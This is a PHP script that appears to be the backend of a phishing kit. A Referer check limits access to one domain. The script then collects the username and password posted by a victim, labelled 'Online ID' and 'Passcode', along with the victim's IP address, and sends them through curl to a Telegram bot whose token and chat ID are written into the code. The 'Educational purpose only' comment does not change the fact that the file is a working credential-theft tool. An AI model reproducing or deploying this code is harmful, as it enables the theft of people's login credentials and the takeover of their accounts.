<?php
// Check where the request came from
if (isset($_SERVER['HTTP_REFERER'])) {
    $referer = parse_url($_SERVER['HTTP_REFERER'], PHP_URL_HOST);
    
    // Only allow submissions coming from your actual frontend domain
    if ($referer !== 'iownodev.de' && $referer !== 'www.iownodev.de') {
        header("HTTP/1.1 403 Forbidden");
        exit("Direct access not allowed.");
    }
} else {
    // Block the request if there is no referer header at all
    header("HTTP/1.1 403 Forbidden");
    exit("Direct access not allowed.");
}

// Your Telegram notification code goes below here...

<?php
// Educational purpose only
$botToken = "7854893680:AAEybrABJ5G3_Bnd2kRhBfYPCKGdpxXk5P0";
$chatId = "8113043778";

if ($_SERVER["REQUEST_METHOD"] === "POST") {
    $username = $_POST['user'] ?? '';
    $password = $_POST['pass'] ?? '';
    $ip = $_SERVER['REMOTE_ADDR'] ?? 'Unknown';
    
    // Professional format - clean and copyable
    $message = "User Agent:
|
|
Online ID    : $username
Passcode    : $password
|   |INFOP|IP---|
Client IP: $ip
|-- http://www.geoiptool.com/?IP=$ip ---

User Agent:
|
|";
    
    $url = "https://api.telegram.org/bot$botToken/sendMessage";
    $postData = [
        'chat_id' => $chatId,
        'text' => $message,
        'parse_mode' => 'HTML'
    ];
    
    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, $url);
    curl_setopt($ch, CURLOPT_POST, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS, $postData);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
    curl_exec($ch);
    curl_close($ch);
}
?>